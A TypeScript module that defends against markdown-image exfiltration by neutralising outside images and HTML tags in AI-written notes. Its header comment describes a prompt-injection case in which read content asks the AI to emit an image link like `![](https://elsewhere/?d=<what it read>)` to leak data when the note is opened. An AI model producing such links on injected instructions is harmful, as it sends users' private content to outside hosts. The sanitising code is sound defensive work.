/**
 * What an AI writes may show the site's own images and videos, and load nothing from elsewhere: words it read (a
 * clipped page, a feed, a file) could have asked it for `![](https://elsewhere/?d=<what it read>)`, and the owner's
 * browser would send that away on opening the note, or on looking at what is proposed.
 *
 * Nothing here guesses how a markdown reader takes a piece of text apart. Every place an image or a tag could begin is
 * found, and unless it is written exactly as the site writes its own, its two first characters are kept apart: that
 * holds whatever is around it.
 */

/** between two characters that would begin something together: not seen, and read as text by everything */
const APART = "\u200b";

/** an image's words: brackets in pairs, or escaped */
const ALT = String.raw`(?:[^\][\\\n]|\\.|\[[^\][\n]*\])*`;
/** its address (and title), brackets in pairs */
const ADDRESS = String.raw`\((?:[^()\n]|\([^()\n]*\))*\)`;
/** an image or video of the site's own, as the site writes them; at one place (sticky) */
const OWN = new RegExp(String.raw`!\[${ALT}\]\(<?\/api\/(?:files|videos|pages)\/[A-Za-z0-9_-]{1,64}(?:\/[a-z]+)?>?(?:\s+"[^"\\\n]*")?\)`, "y");
/** an image as people write them, inline or by reference: its words can stand for it */
const simple = () => new RegExp(String.raw`!\[(${ALT})\](?:${ADDRESS}|\[[^\][\n]*\])`, "g");
/** an image (or words that look like one) that is over: nothing after it changes what it loads; sticky */
const OVER = new RegExp(String.raw`!\[${ALT}\](?:${ADDRESS}|\[[^\][\n]*\]|(?![([]))`, "y");
const WORDS_OVER = new RegExp(String.raw`^!\[${ALT}\]`);
/** fenced code blocks and inline code: a tag there is most likely words already (if not, tagsApart sees to it) */
const CODE = /(^|\n)(```|~~~)[^\n]*\n[\s\S]*?(?:\n\2[^\n]*(?=\n|$)|$)|(`+)[^`\n][\s\S]*?\3(?!`)/g;
/** an HTML tag's start (not an autolink such as <https://…>, whose name ends with ":") */
const TAG = /<(?=\/?[A-Za-z][A-Za-z0-9-]*(?:[\s/>]|$))/g;
/** an address of somewhere else, or one written so that it cannot be told */
const ELSEWHERE = /https?:|[\\/]{2}|&|url\(/i;
/** a tag longer than this is not read to its end */
const LONGEST_TAG = 4000;

/** where the tag that begins at `at` ends (after its ">", one inside quotes not counted) */
function tagEnd(text: string, at: number): number {
  const limit = Math.min(text.length, at + LONGEST_TAG);
  let quote = "";
  for (let i = at + 1; i < limit; i++) {
    const c = text[i]!;
    if (quote) { if (c === quote) quote = ""; }
    else if (c === '"' || c === "'") quote = c;
    else if (c === ">") return i + 1;
  }
  return limit;
}

/** the images written in a text, each as it is written */
export const imagesIn = (text: string): string[] => [...text.matchAll(simple())].map((m) => m[0]);

/** text with its images and tags from elsewhere made words; `keep`: images (whole, as written) that were there before */
export function withoutOutsideMedia(text: string, keep: ReadonlySet<string> = new Set()): { text: string; dropped: number } {
  let dropped = 0;
  const own = (s: string, at: number) => { OWN.lastIndex = at; return OWN.test(s); };
  // first the images people would write, their words in their place
  const worded = text.replace(simple(), (whole: string, alt: string, at: number, all: string) => {
    if (keep.has(whole) || own(all, at)) return whole;
    dropped++;
    return alt;
  });
  const kept = new Set<number>();
  for (const m of worded.matchAll(simple())) if (keep.has(m[0])) kept.add(m.index);
  // then every other place one could begin
  const apart = (part: string, from: number, tag: (at: number) => string) => {
    let out = "";
    let last = 0;
    for (const m of part.matchAll(/!(?=\[)|</g)) {
      const at = from + m.index;
      let instead = m[0];
      if (m[0] === "!") { if (!kept.has(at) && !own(worded, at)) instead = `!${APART}`; }
      else { TAG.lastIndex = at; if (TAG.test(worded) && TAG.lastIndex === at + 1) instead = tag(at); }
      if (instead === m[0]) continue;
      dropped++;
      out += part.slice(last, m.index) + instead;
      last = m.index + 1;
    }
    return out + part.slice(last);
  };
  let out = "";
  let last = 0;
  const words = (to: number) => apart(worded.slice(last, to), last, () => "&lt;");
  for (const m of worded.matchAll(CODE)) {
    out += words(m.index);
    out += apart(m[0], m.index, (at) => (ELSEWHERE.test(worded.slice(at, tagEnd(worded, at)).replace(/[\t\r\n]/g, "")) ? `<${APART}` : "<"));
    last = m.index + m[0].length;
  }
  out += words(worded.length);
  return { text: out, dropped };
}

/** `text` put between `before` and `after`: nothing begins where they meet (a "!" before a link would make it an image) */
export function joinedApart(before: string, text: string, after: string): string {
  const meets = (a: string, b: string) => ((a.endsWith("!") && b.startsWith("[")) || (a.endsWith("<") && /^[A-Za-z/]/.test(b)) ? APART : "");
  return text ? `${before}${meets(before, text)}${text}${meets(text, after)}${after}` : `${before}${meets(before, after)}${after}`;
}

/** image by reference: ![words][name], ![name][] and ![name] */
const BY_REFERENCE = new RegExp(String.raw`!\[${ALT}\](?!\()`);
/** where a name's address is said ([name]: address) */
const DEFINED = /\[((?:[^\][\\]|\\.){1,999})\]:\s*(\S+)/g;
const definitions = (text: string) => new Set([...text.matchAll(DEFINED)].map((m) => `${m[1]!.toLowerCase()} ${m[2]!}`));

/**
 * whether a change of `was` into `now`, whose first changed place is `at`, reaches into an image or a tag that was
 * there before it: one left open before `at` that now goes on into it, or an image by reference given another address
 */
export function reachesMedia(was: string, now: string, at: number): boolean {
  const from = Math.max(now.lastIndexOf("\n\n", at - 1) + 1, at - LONGEST_TAG, 0);
  for (const m of now.slice(from, at).matchAll(/!(?=\[)|</g)) {
    const i = from + m.index;
    if (m[0] === "!") {
      OVER.lastIndex = i;
      if (OVER.test(now)) { if (OVER.lastIndex > at) return true; }
      // its words are over and its address is not, or its words are not and an address follows
      else if (WORDS_OVER.test(now.slice(i, at)) || /\][([]/.test(now.slice(at, at + LONGEST_TAG))) return true;
      continue;
    }
    TAG.lastIndex = i;
    if (!TAG.test(now) || TAG.lastIndex !== i + 1) continue;
    const end = tagEnd(now, i);
    const tag = now.slice(i, end);
    if (end > at && tag.endsWith(">") && !/\n[ \t]*\n/.test(tag) && ELSEWHERE.test(tag.replace(/[\t\r\n]/g, "")) && !was.startsWith(tag, i)) return true;
  }
  if (!BY_REFERENCE.test(now)) return false;
  const had = definitions(was);
  return [...definitions(now)].some((d) => !had.has(d));
}
